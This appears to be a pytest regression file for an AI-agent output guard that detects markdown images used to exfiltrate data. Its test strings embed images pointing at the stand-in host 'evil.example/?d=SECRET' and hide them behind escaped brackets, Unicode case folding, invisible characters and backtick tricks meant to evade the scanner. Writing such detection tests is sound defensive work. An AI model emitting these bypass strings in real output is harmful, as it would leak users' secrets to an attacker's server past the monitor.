"""Regressions for the round-6 middleware detection review: markdown images that a renderer
draws but the exfil scan read as plain links or as nothing at all."""

from __future__ import annotations

import pytest

from agentsec.middleware.validators import Action, ExfilLinkValidator, OutputGuard

_EVIL = "//evil.example/?d=SECRET"


# A backslash-escaped bracket is allowed in a CommonMark link label.
@pytest.mark.parametrize(
    "text",
    [
        f"![a\\]b]\n\n[a\\]b]: {_EVIL}",
        f"![x][a\\]b]\n\n[a\\]b]: {_EVIL}",
        f"![a\\[b]\n\n[a\\[b]: {_EVIL}",
        f"![a\\]b][]\n\n[a\\]b]: {_EVIL}",
    ],
)
def test_escaped_bracket_label_image_is_caught(text: str) -> None:
    result = OutputGuard.default().process(text)
    assert any("image" in v.message for v in result.violations)
    assert "evil.example" not in result.text


def test_escaped_bracket_label_link_is_redacted() -> None:
    result = OutputGuard.default().process(f"[click][a\\]b]\n\n[a\\]b]: {_EVIL}")
    assert "evil.example" not in result.text


# Each is an image to markdown-it, so it must not drop to links_action=WARN.
@pytest.mark.parametrize(
    "text",
    [
        f"![\u0131]\n\n[i]: {_EVIL}",  # dotless i: "I" after toLowerCase().toUpperCase()
        f"![a\ufeffb]\n\n[a b]: {_EVIL}",  # U+FEFF is JS whitespace
        f"<https://ok.example/`>![a]({_EVIL})<https://ok.example/`>",  # autolinks, not code
        f'<a title="`">![a]({_EVIL})<a title="`">',  # raw HTML, not code
    ],
)
def test_image_is_not_downgraded_to_link(text: str) -> None:
    v = ExfilLinkValidator(["ok.example"], links_action=Action.WARN)
    found = v.check(text)
    assert any("image" in x.message and x.action is Action.REDACT for x in found), found


def test_code_span_still_hides_image_when_no_angle_brackets() -> None:
    v = ExfilLinkValidator(["ok.example"], links_action=Action.WARN)
    found = v.check(f"see `![a]({_EVIL})` here")
    assert not any("image" in x.message for x in found)


# Backticks that open no code span to a renderer: escaped, or taken by a link destination,
# title or definition. The image between them is still an image.
@pytest.mark.parametrize(
    "text",
    [
        f"\\`![a]({_EVIL})`",
        f"\\`![a]`\n\n[a]: {_EVIL}",
        f"\\``![a]({_EVIL})``",
        f"\\`` foo `![a]({_EVIL})`",  # the escape leaves "`", which closes at the next "`"
        f"[x](https://ok.example/`) ![a]({_EVIL}) `",
        f'[x](https://ok.example/ "`") ![a]({_EVIL}) `',
        f'[r]: https://ok.example/ "`"\n![a]({_EVIL}) `',
        f"[x][a`] ![b]({_EVIL}) `\n\n[a`]: https://ok.example/",
    ],
)
def test_literal_backtick_does_not_hide_image(text: str) -> None:
    v = ExfilLinkValidator(["ok.example"], links_action=Action.WARN)
    found = v.check(text)
    assert any("image" in x.message and x.action is Action.REDACT for x in found), found


def test_escaped_backslash_backtick_still_opens_code_span() -> None:
    v = ExfilLinkValidator(["ok.example"], links_action=Action.WARN)
    found = v.check(f"see \\\\`![a]({_EVIL})` here")  # "\\" is a literal backslash
    assert not any("image" in x.message for x in found)
